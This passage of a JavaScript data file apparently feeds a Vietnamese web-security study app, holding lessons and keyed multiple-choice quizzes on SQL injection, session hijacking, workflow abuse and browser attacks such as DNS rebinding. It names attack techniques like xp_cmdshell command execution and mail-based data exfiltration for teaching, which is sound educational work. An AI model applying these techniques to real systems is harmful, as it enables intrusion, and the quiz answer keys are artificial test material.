    {q:'Để lấy dữ liệu từ bảng khác qua lỗi SQL injection, tin tặc thường dùng:', o:['UNION SELECT','INNER JOIN','CREATE VIEW','ALTER TABLE'], a:0},
    {q:'Biến @@version trong MS SQL trả về:', o:['Phiên bản của máy chủ CSDL','Tên người dùng hiện tại','Số bảng trong CSDL','Địa chỉ IP máy chủ'], a:0},
    {q:'Bảng hệ thống nào của MS SQL giúp liệt kê danh sách bảng người dùng (type = U)?', o:['sys.objects','sys.users','information.tables','master.logs'], a:0},
    {q:'Thủ tục mở rộng nào của MS SQL cho phép thực hiện lệnh hệ điều hành?', o:['xp_cmdshell','sp_send_dbmail','sp_who','xp_logininfo'], a:0},
    {q:'Thủ tục sp_send_dbmail có thể bị lạm dụng để:', o:['Gửi dữ liệu đánh cắp ra ngoài qua email','Chạy lệnh HĐH','Tạo trigger','Sao lưu CSDL'], a:0},
    {q:'Biện pháp nào giúp ngăn SQL injection hiệu quả do tách dữ liệu khỏi mã?', o:['Dùng thủ tục/câu truy vấn tham số hóa','Dùng tài khoản sa cho ứng dụng','Hiển thị lỗi chi tiết','Dùng GET thay POST'], a:0},
    {q:'Vì sao không nên dùng tài khoản sa/root cho ứng dụng kết nối CSDL?', o:['Nếu bị chèn mã, tin tặc có toàn quyền trên CSDL và hệ thống','Vì sa chạy chậm hơn','Vì sa không hỗ trợ SELECT','Vì sa không thể kết nối từ xa'], a:0},
    {q:'Công cụ tự động phát hiện và khai thác SQL injection được nêu là:', o:['SQLmap','Firesheep','NoScript','Wireshark'], a:0},
    {q:'Chèn mã SQL "mù" (blind) lấy thông tin cấu trúc CSDL từ đâu?', o:['Log lỗi chi tiết và các lệnh truy vấn thông tin CSDL','Cookie của người dùng','Bộ nhớ đệm DNS','File cấu hình router'], a:0}
  ]
});

LESSONS.push({
  id: 'web6', subject: 'web', chapter: 'w2',
  title: 'Tấn công vào cơ chế xác thực và phiên',
  summary: 'Tấn công dùng lại token phiên, vét cạn, nghe lén (tcpdump, Wireshark, Firesheep), lạm dụng khôi phục mật khẩu; phòng chống: HMAC cookie, SSL/TLS, OTP, OAuth/OpenID, CAPTCHA, khóa tài khoản.',
  source: 'Slide WebDBSecurity Chương 2, mục 2.4',
  html: `
<h2>1. Các dạng tấn công cơ chế xác thực</h2>
<ul>
<li><b>Đánh cắp và dùng lại token phiên (session token replay)</b>: lấy cookie/session ID qua XSS, nghe lén, URL… rồi dùng lại để mạo danh.</li>
<li><b>Vét cạn (brute force)</b> và tấn công từ điển: thử lần lượt mật khẩu; đoán token phiên nếu sinh yếu.</li>
<li><b>Nghe lén (sniffing)</b> khi truyền không mã hóa: công cụ <b>tcpdump, Wireshark</b>; <b>Firesheep</b> (tiện ích Firefox) bắt cookie phiên trên Wi-Fi công cộng.</li>
<li><b>Lạm dụng chức năng khôi phục/đặt lại mật khẩu</b>: câu hỏi bí mật dễ đoán, link đặt lại không an toàn.</li>
<li>Kết hợp <b>XSS, SQL injection</b> để đánh cắp thông tin đăng nhập; phishing.</li>
</ul>

<h2>2. Phòng chống</h2>
<ul>
<li>Bảo vệ cookie: dùng <b>HMAC</b> để chống sửa đổi; token ngẫu nhiên mạnh; đặt hạn sống.</li>
<li>Dùng <b>SSL/TLS</b> cho toàn bộ phiên, không chỉ trang đăng nhập.</li>
<li>Xác thực mạnh: <b>OTP</b>, xác thực 2 nhân tố; dùng dịch vụ xác thực bên thứ ba <b>OAuth / OpenID</b>.</li>
<li><b>CAPTCHA</b> chống tự động vét cạn.</li>
<li><b>Ngưỡng khóa tài khoản</b> (ví dụ bài giảng): sai <b>3 lần trong 10 phút → khóa 1 giờ</b>; sai <b>5 lần trong 2 giờ → khóa 1 ngày</b>.</li>
<li>Ghi <b>logs</b> đăng nhập, giám sát bất thường; biện pháp <b>chống phishing</b>, đào tạo người dùng.</li>
</ul>
`,
  quiz: [
    {q:'Tấn công dùng lại token phiên (session replay) là:', o:['Đánh cắp session ID/cookie rồi dùng lại để mạo danh người dùng','Đoán mật khẩu bằng từ điển','Chèn mã SQL vào form đăng nhập','Làm ngập máy chủ bằng yêu cầu'], a:0},
    {q:'Firesheep là công cụ dùng để:', o:['Bắt cookie phiên trên mạng Wi-Fi không mã hóa','Rà quét SQL injection','Chặn quảng cáo','Mã hóa cookie'], a:0},
    {q:'Công cụ nghe lén gói tin được nêu trong bài giảng là:', o:['tcpdump và Wireshark','SQLmap và Burp','NoScript và HTTPS Everywhere','KeePass và SQLDict'], a:0},
    {q:'Biện pháp chống sửa đổi nội dung cookie là:', o:['Dùng HMAC cho cookie','Lưu cookie dạng rõ','Tăng thời hạn cookie','Gửi cookie qua URL'], a:0},
    {q:'Để chống nghe lén thông tin xác thực, cần:', o:['Dùng SSL/TLS cho toàn bộ phiên làm việc','Chỉ mã hóa trang chủ','Dùng GET để gửi mật khẩu','Tắt cookie'], a:0},
    {q:'OAuth và OpenID được nêu như là:', o:['Giải pháp xác thực qua bên thứ ba','Công cụ tấn công brute force','Giao thức định tuyến','Thuật toán băm'], a:0},
    {q:'CAPTCHA chủ yếu giúp chống lại:', o:['Tấn công vét cạn tự động','Nghe lén trên đường truyền','Tràn bộ đệm','DNS rebinding'], a:0},
    {q:'Theo ví dụ ngưỡng khóa trong bài giảng, sai 3 lần trong 10 phút thì:', o:['Khóa tài khoản 1 giờ','Khóa vĩnh viễn','Khóa 1 ngày','Chỉ cảnh báo'], a:0},
    {q:'Theo ví dụ ngưỡng khóa, sai 5 lần trong 2 giờ thì:', o:['Khóa tài khoản 1 ngày','Khóa 1 giờ','Khóa 10 phút','Xóa tài khoản'], a:0},
    {q:'Chức năng nào thường bị lạm dụng để chiếm tài khoản nếu thiết kế kém?', o:['Khôi phục/đặt lại mật khẩu','Đăng xuất','Đổi giao diện','Tìm kiếm sản phẩm'], a:0},
    {q:'Mật khẩu một lần (OTP) giúp chống tốt dạng tấn công nào?', o:['Dùng lại mật khẩu đánh cắp được (replay)','Tràn bộ đệm','XXE','Duyệt đường dẫn'], a:0}
  ]
});

LESSONS.push({
  id: 'web7', subject: 'web', chapter: 'w2',
  title: 'Lỗi thiết kế, tấn công trình duyệt và quyền riêng tư',
  summary: 'Lạm dụng luồng công việc, lỗi chính sách (iPod 2008, iTunes/Amazon 2009, bình chọn Time), lỗi cài đặt mật mã; tấn công trình duyệt, SOP, DNS rebinding, theo dõi; phòng chống.',
  source: 'Slide WebDBSecurity Chương 2, mục 2.5 – 2.7',
  html: `
<h2>1. Tấn công khai thác lỗi thiết kế</h2>
<ul>
<li><b>Lạm dụng luồng công việc (workflow)</b>: bỏ qua bước, đảo thứ tự bước (ví dụ bỏ qua bước thanh toán, dùng lại mã giảm giá nhiều lần).</li>
<li><b>Khai thác lỗi chính sách (policy)</b>:
<ul><li><b>iPod 2008</b>: Apple cho đổi máy lỗi lấy máy mới <i>trước khi</i> nhận máy lỗi. Kẻ lừa đảo dùng thẻ tín dụng hạn mức thấp, lấy hơn <b>9000</b> iPod Shuffle, bán thu 75.000 USD.</li>
<li><b>iTunes/Amazon 2009</b>: dùng ~1500 thẻ tín dụng đánh cắp mua chính các track nhạc mình tải lên để nhận tiền chia sẻ (khoảng 300.000 USD) – một dạng rửa tiền.</li>
<li><b>Bình chọn của tạp chí Time 2009</b>: giá trị <b>salt</b> nhúng trong chương trình <b>Flash</b> và kiểm tra ở client; tin tặc dịch ngược Flash và gian lận kết quả.</li></ul></li>
<li><b>Mẫu thiết kế không an toàn</b>: tin tưởng dữ liệu phía client (giá, số lượng trong trường ẩn).</li>
<li><b>Lỗi cài đặt mật mã</b>: dùng số giả ngẫu nhiên yếu, tự chế thuật toán (ví dụ <b>XOR</b> đơn giản), lưu khóa trong mã nguồn.</li>
</ul>
<p>Phòng chống: phân tích nghiệp vụ và mô hình hóa mối đe dọa từ khâu thiết kế, kiểm tra trạng thái ở phía máy chủ, dùng thư viện mật mã chuẩn, kiểm thử lạm dụng.</p>

<h2>2. Tấn công trình duyệt và quyền riêng tư</h2>
<ul>
<li><b>Mã độc</b> và <b>plug-in</b> độc hại/có lỗi chiếm quyền trình duyệt.</li>
<li><b>Same Origin Policy (SOP)</b>: script chỉ được truy cập tài nguyên cùng <b>giao thức + tên miền + cổng</b>. Tin tặc tìm cách vượt qua, ví dụ <b>DNS rebinding</b> (đổi bản ghi DNS để tên miền của tin tặc trỏ tới IP nội bộ).</li>
<li>Nghe lén trên mạng (ví dụ bộ công cụ <b>dsniff</b>).</li>
<li><b>Theo dõi người dùng</b> bằng tracking token, cookie bên thứ ba, lịch sử duyệt…</li>
</ul>
<p>Phòng chống: dùng <b>SSL/TLS</b>; duyệt web an toàn với <b>NoScript</b>, <b>HTTPS Everywhere</b>; <b>cách ly trình duyệt</b> (sandbox, máy ảo); dùng <b>Tor</b> để ẩn danh; <b>DNSSEC</b> chống giả mạo DNS.</p>

<h2>3. Một số tình huống điển hình (2.7)</h2>
<ol>
<li><b>Đánh lừa tính năng đổi mật khẩu</b>: mã coi "mật khẩu hiện tại rỗng" là admin → tài khoản thường gửi yêu cầu bỏ trống trường này để đổi mật khẩu người khác. Phòng: tách giao diện admin, kiểm tra quyền chặt.</li>
<li><b>Tấn công tính năng đặt hàng</b>: 4 bước (chọn hàng → xác nhận giỏ → <b>thanh toán</b> → giao hàng); tin tặc làm bước 1, 2 rồi nhảy thẳng sang bước 4, bỏ qua thanh toán. Phòng: máy chủ kiểm tra trình tự bước.</li>
<li>Tấn công tính năng mua bảo hiểm trực tuyến.</li>
<li>Tấn công tính năng đăng ký tài khoản ngân hàng trực tuyến.</li>
<li>Xóa các bản ghi logs.</li>
</ol>
`,
  quiz: [
    {q:'Bỏ qua bước thanh toán trong quy trình mua hàng là ví dụ của:', o:['Lạm dụng luồng công việc (workflow)','Tấn công XSS','Tràn bộ đệm','SQL injection'], a:0},
    {q:'Cuộc bình chọn của tạp chí Time bị thao túng chủ yếu do:', o:['Khóa bí mật (salt) đặt trong file Flash phía client','Lỗi SQL injection','Lỗi tràn bộ đệm IIS','DNS rebinding'], a:0},
    {q:'Lỗi cài đặt mật mã điển hình là:', o:['Dùng số giả ngẫu nhiên yếu hoặc XOR tự chế','Dùng AES với khóa 256 bit','Dùng thư viện mật mã chuẩn','Dùng TLS 1.3'], a:0},
    {q:'Same Origin Policy yêu cầu hai tài nguyên trùng nhau ở:', o:['Giao thức, tên miền và cổng','Chỉ tên miền','Chỉ địa chỉ IP','Tên file và đường dẫn'], a:0},
    {q:'DNS rebinding là kỹ thuật dùng để:', o:['Vượt qua Same Origin Policy để truy cập tài nguyên nội bộ','Tăng tốc phân giải DNS','Mã hóa truy vấn DNS','Chặn quảng cáo'], a:0},
    {q:'Công cụ nào dùng để chặn script chạy tự động trên trình duyệt?', o:['NoScript','dsniff','tcpdump','SQLmap'], a:0},
    {q:'DNSSEC giúp chống lại:', o:['Giả mạo phản hồi DNS','XSS','CSRF','Brute force mật khẩu'], a:0},
    {q:'Tor được khuyến nghị dùng để:', o:['Duyệt web ẩn danh, bảo vệ quyền riêng tư','Rà quét lỗ hổng','Sao lưu CSDL','Tăng tốc độ mạng'], a:0},
    {q:'Tin tưởng giá sản phẩm gửi lên từ trường ẩn của form là ví dụ của:', o:['Mẫu thiết kế không an toàn','Phòng vệ nhiều lớp','Mã hóa đầu ra','Kiểm toán CSDL'], a:0},
    {q:'Trong vụ iPod 2008, lỗi chính sách bị khai thác là:', o:['Cho đổi máy mới trước khi nhận được máy lỗi','Website dính SQL injection','Mật khẩu admin mặc định','Không dùng HTTPS'], a:0},
    {q:'Trong tình huống tấn công tính năng đặt hàng, tin tặc bỏ qua bước nào?', o:['Nhập thông tin thanh toán','Chọn sản phẩm','Xác nhận giỏ hàng','Nhập thông tin giao hàng'], a:0},
    {q:'Biện pháp tốt nhất chống lỗi thiết kế là:', o:['Phân tích, mô hình hóa mối đe dọa từ khâu thiết kế và kiểm tra trạng thái ở máy chủ','Chỉ cài tường lửa mạng','Tăng cấu hình phần cứng máy chủ','Ẩn mã nguồn JavaScript'], a:0}
  ]
});
